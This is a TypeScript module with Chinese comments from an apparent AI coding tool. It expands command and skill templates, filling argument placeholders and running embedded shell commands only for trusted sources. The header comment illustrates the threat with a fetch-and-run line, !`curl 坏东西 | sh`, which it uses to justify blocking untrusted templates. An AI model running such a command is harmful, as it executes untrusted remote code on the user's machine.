/**
 * 命令／技能模板的展开 —— 第 57 项 + 第 106 项
 *
 * ## 两件事
 *
 * 1. **占位符替换**：把用户敲的参数填进模板里。
 * 2. **内嵌执行**（第 57 项）：模板里可以写 `` !`git diff --stat` ``，
 *    **发给模型之前先把这条命令跑掉、换成它的输出**。
 *    写 `/commit` 这类命令时特别有用——不用先让模型调一次工具去看 diff。
 *
 * ## 🔴 硬安全边界（第 57 + 106 项原文）
 *
 * **远端来的技能一律禁止内嵌执行。** 判据只有一句：远端来的、不可信，
 * 绝不执行内嵌 shell。一个 MCP 服务器下发的技能里写一句 `` !`curl 坏东西 | sh` ``，
 * 用户敲一下就中招了——他以为自己只是调了个命令。
 * 所以 `trusted` 不是可选项、不给默认值，**每个调用点都必须显式表态**。
 *
 * ## 廉价子串检查那道门
 *
 * **绝大多数技能里根本没有 `!`**，所以先用一次
 * 廉价的子串检查挡掉绝大多数，命中了才走完整解析——
 * 展开是每次敲命令都要走的路径，白跑一遍正则不值当。
 */

import { ErrorKind, TideError } from "../errors.ts";
import { log } from "../log/logger.ts";
import { tokenizeCommandLine } from "../tokenize.ts";
import { runCommand } from "../tools/shell.ts";

/** 内嵌执行单条命令的超时。模板展开是同步挡在用户面前的，不能久等。 */
const EMBEDDED_TIMEOUT_MS = 30_000;

/** 单条内嵌命令的输出上限，超了截断并明说。 */
const EMBEDDED_OUTPUT_LIMIT = 8_000;

/** 一次展开里最多跑几条内嵌命令。防一份模板里塞 50 条把人卡死。 */
const MAX_EMBEDDED_COMMANDS = 10;

export interface TemplateContext {
  /** 用户敲在命令名后面的整串参数。 */
  args: string;
  /** 技能所在目录，`${TIDE_SKILL_DIR}` 用。 */
  skillDir?: string;
  /** 当前会话 id，`${TIDE_SESSION_ID}` 用。 */
  sessionId?: string;
  /** 跑内嵌命令的工作目录。 */
  cwd: string;
  /**
   * 🔴 这份模板可不可信——**决定内嵌执行做不做**（第 57／106 项的硬边界）。
   * 🔴 判据是「**这份东西是不是你自己放的**」，不是「它在不在本地磁盘上」（第 217 项）。
   * 可信：你自己写的命令、用户级技能（`<数据根>/skills/`）、**信任过的工作区**里的仓库技能。
   * 不可信：没过信任闸的仓库自带技能、MCP 服务器与插件市场下发的。
   *
   * ⚠️ 这行以前写的是「**本地写的**命令和技能可信」——第 217 项之后那句不成立了
   * （仓库技能也在本地磁盘上，但它是 clone 来的）。下面 `if (!ctx.trusted)` 那段
   * 的文案当时改了，**这里漏了**。
   * 没有默认值：每个调用点必须自己想清楚。
   */
  trusted: boolean;
  signal: AbortSignal;
}

// ── 占位符（第 106 项）──────────────────────────────────────────────

/**
 * 把参数串切成词。带引号的整体算一个词——`/foo "a b" c` 是两个参数不是三个。
 */
export function splitArgs(args: string): string[] {
  // 🔴 第 251 项：分词走 `tokenize.ts` 那一份。
  // 权限闸的 `readTargets` 用的是同一条判据——在这儿单独改，那边不会跟着变。
  return tokenizeCommandLine(args);
}

/**
 * 展开占位符。**先做这一步，再做内嵌执行**——
 * 这样 `` !`grep $1 x.txt` `` 里的 `$1` 能先被填上。
 *
 * 支持（第 106 项定的全集）：
 *   `$ARGUMENTS`      整串参数
 *   `$ARGUMENTS[N]`   第 N 个词（0 起）
 *   `$1` `$2` …       第 N 个词（1 起，惯例）
 *   `$名字`           命名参数，取 `名字=值` 形式
 *   `${TIDE_SKILL_DIR}` / `${TIDE_SESSION_ID}`
 */
export function expandPlaceholders(template: string, ctx: TemplateContext): string {
  const words = splitArgs(ctx.args);
  /** `名字=值` 形式的命名参数。 */
  const named = new Map<string, string>();
  for (const word of words) {
    const eq = word.indexOf("=");
    if (eq > 0) named.set(word.slice(0, eq), word.slice(eq + 1));
  }

  // 🔴 `${TIDE_SKILL_DIR}` 的反斜杠必须归一（第 106 项点名，"这条别漏"）。
  // 不归一的话，技能里拼出来的 Windows 路径会带上 `\t`、`\n` 这种，
  // 在下游被当转义序列吃掉——而且是静默的。
  const skillDir = ctx.skillDir?.replace(/\\/g, "/");

  /**
   * 🔴 **一趟扫完，不许分成几轮 `replace`**（2026-08-04 第三轮审出来的 P0）。
   *
   * ## 病灶
   *
   * 原来是六个 `replace` 顺着跑。`$ARGUMENTS` 在第四轮被换成**用户原话**，
   * 而第五、六轮（`$数字`、`$名字`）会**接着扫那段刚填进去的原话**。
   * 实跑：
   *
   * ```
   * 模板「请照做：$ARGUMENTS」 args「把 sed 里的 $1 换成 $2」
   *   → 「请照做：把 sed 里的 把 换成 sed」        ← $1/$2 被当占位符替掉了
   * 模板「$ARGUMENTS」        args「价格是 $100，别改成 $200」
   *   → 「价格是 ，别改成 」                       ← 数字整个被吃掉（words[99] 不存在→空串）
   * 模板「$ARGUMENTS」        args「branch=main 说明 $branch」
   *   → 「branch=main 说明 main」
   * ```
   *
   * 生产可达：`skills/skill-tool.ts` → `renderSkillBody` → 这里，
   * 而 `args` 直接来自**模型的工具调用**。聊 sed／正则／CI 变量时提到
   * `$1`、`$名字` 是常态，于是模型收到的指令被**静默改写**。
   *
   * 原来那句注释只防了一个方向（「命名参数放最后：它的模式最宽，先跑会把上面几种吃掉」），
   * 没防**后跑的会去吃已经替进来的用户文本**——这是同一件事的另一半。
   *
   * ## 落法
   *
   * 一条带分支的正则、一次 `replace`。**替换结果不会被再次扫描**，
   * 这是 `String.replace` 的语义保证，比"小心安排顺序"可靠。
   * 分支顺序仍然要讲究（长的、具体的在前），那是**同一趟内**的匹配优先级。
   */
  const PLACEHOLDER =
    /\$\{TIDE_SKILL_DIR\}|\$\{TIDE_SESSION_ID\}|\$ARGUMENTS\[(\d+)\]|\$ARGUMENTS|\$(\d+)|\$([A-Za-z_][A-Za-z0-9_]*)/g;

  return template.replace(
    PLACEHOLDER,
    (whole, indexed: string | undefined, positional: string | undefined, name: string | undefined) => {
      if (whole === "${TIDE_SKILL_DIR}") return skillDir ?? "";
      if (whole === "${TIDE_SESSION_ID}") return ctx.sessionId ?? "";
      if (indexed !== undefined) return words[Number(indexed)] ?? "";
      if (whole === "$ARGUMENTS") return ctx.args;
      if (positional !== undefined) return words[Number(positional) - 1] ?? "";
      // 认不出的命名参数**原样留着**（老行为），别把 `$PATH` 这种吃成空串。
      if (name !== undefined) return named.get(name) ?? whole;
      return whole;
    },
  );
}

// ── 内嵌执行（第 57 项）─────────────────────────────────────────────

/** 行内形式：`` !`命令` ``。 */
const INLINE_BANG = /!`([^`\n]+)`/g;
/** 块形式：```` ```! ```` 开头的代码块。 */
const BLOCK_BANG = /```!\r?\n([\s\S]*?)```/g;

/**
 * 廉价门（绝大多数技能没有 `!`）。
 * 一次子串检查就能挡掉绝大多数模板，不用白跑两个正则。
 */
export function hasEmbeddedCommands(template: string): boolean {
  return template.includes("!`") || template.includes("```!");
}

export interface ExpandOutcome {
  text: string;
  /** 跑过的内嵌命令，排查用。 */
  executed: string[];
  /** 🔴 被安全边界挡下、或跑失败的，要能报出来。 */
  problems: string[];
}

async function runEmbedded(
  command: string,
  ctx: TemplateContext,
  problems: string[],
): Promise<string> {
  try {
    const result = await runCommand({
      command,
      cwd: ctx.cwd,
      shell: "default",
      timeoutMs: EMBEDDED_TIMEOUT_MS,
      signal: ctx.signal,
    });
    const body = result.stdout.trim() || result.stderr.trim();
    if (result.spawnError !== undefined) {
      // 命令没跑起来，说清是"没启动"而不是"退出码未知"——两者排查方向完全不同。
      problems.push(`内嵌命令 \`${command}\` 没能启动：${result.spawnError}`);
    } else if (result.exitCode !== 0) {
      // 不抛——一条内嵌命令失败不该让整个命令用不了，
      // 但要把失败原样嵌进去，让模型看见"这一步没成"。
      problems.push(`内嵌命令 \`${command}\` 退出码 ${result.exitCode ?? "未知"}`);
    }
    if (body.length > EMBEDDED_OUTPUT_LIMIT) {
      problems.push(`内嵌命令 \`${command}\` 的输出超过 ${EMBEDDED_OUTPUT_LIMIT} 字，已截断`);
      return `${body.slice(0, EMBEDDED_OUTPUT_LIMIT)}\n…（输出太长，后面截掉了）`;
    }
    return body;
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    problems.push(`内嵌命令 \`${command}\` 跑不起来：${message}`);
    return `（命令没跑成：${message}）`;
  }
}

/**
 * 完整展开一份模板：占位符 → 内嵌执行。
 *
 * 🔴 `ctx.trusted === false` 时**不跑任何内嵌命令**，原样留着并在 `problems` 里说明。
 * 留原文而不是删掉，是为了让人看得见"这里本来有条命令，被拦了"。
 */
export async function expandTemplate(
  template: string,
  ctx: TemplateContext,
): Promise<ExpandOutcome> {
  const problems: string[] = [];
  const executed: string[] = [];
  let text = expandPlaceholders(template, ctx);

  if (!hasEmbeddedCommands(text)) return { text, executed, problems };

  if (!ctx.trusted) {
    // 第 57／106 项的硬边界。**这一条不许加任何"除非…"的例外。**
    log.warn("template.embedded_blocked", { reason: "模板来源不可信" });
    /**
     * 🔴 措辞要覆盖**全部**不可信来源，别只说"远端下发"。
     *
     * 第 217 项之后又多了一档：**没过目录信任闸的仓库自带技能**——
     * 它明明在本地磁盘上，文案要是只说"不是本地来的"，
     * 人会以为报错报错了，然后往别处找原因。
     */
    problems.push(
      "这份模板里有内嵌命令，但它的来源不可信，已跳过不执行（正文里那几行原样留着）。" +
        "两种情况会走到这里：① 远端下发的技能（MCP、插件市场）一律禁止内嵌执行；" +
        "② 仓库自带的技能，而这个工作区还没过信任闸——`/trust` 信任它之后就能跑了。",
    );
    return { text, executed, problems };
  }

  // 先收集，再串行跑——收集阶段能拿到总数，好卡上限。
  const jobs: Array<{ placeholder: string; command: string; block: boolean }> = [];
  for (const m of text.matchAll(BLOCK_BANG)) {
    jobs.push({ placeholder: m[0], command: (m[1] ?? "").trim(), block: true });
  }
  for (const m of text.matchAll(INLINE_BANG)) {
    jobs.push({ placeholder: m[0], command: (m[1] ?? "").trim(), block: false });
  }

  if (jobs.length > MAX_EMBEDDED_COMMANDS) {
    throw new TideError(
      ErrorKind.InvalidArgument,
      `这份模板里有 ${jobs.length} 条内嵌命令，超过上限 ${MAX_EMBEDDED_COMMANDS} 条`,
      { guidance: "把要跑的命令合并一下，或者让模型自己去调工具。" },
    );
  }

  for (const job of jobs) {
    if (job.command === "") continue;
    const output = await runEmbedded(job.command, ctx, problems);
    executed.push(job.command);
    // 块形式换成代码块，行内形式直接替文本——保持原来的排版意图。
    const replacement = job.block ? `\`\`\`\n${output}\n\`\`\`` : output;
    text = text.replace(job.placeholder, () => replacement);
  }

  log.info("template.expanded", { executed: executed.length, problems: problems.length });
  return { text, executed, problems };
}
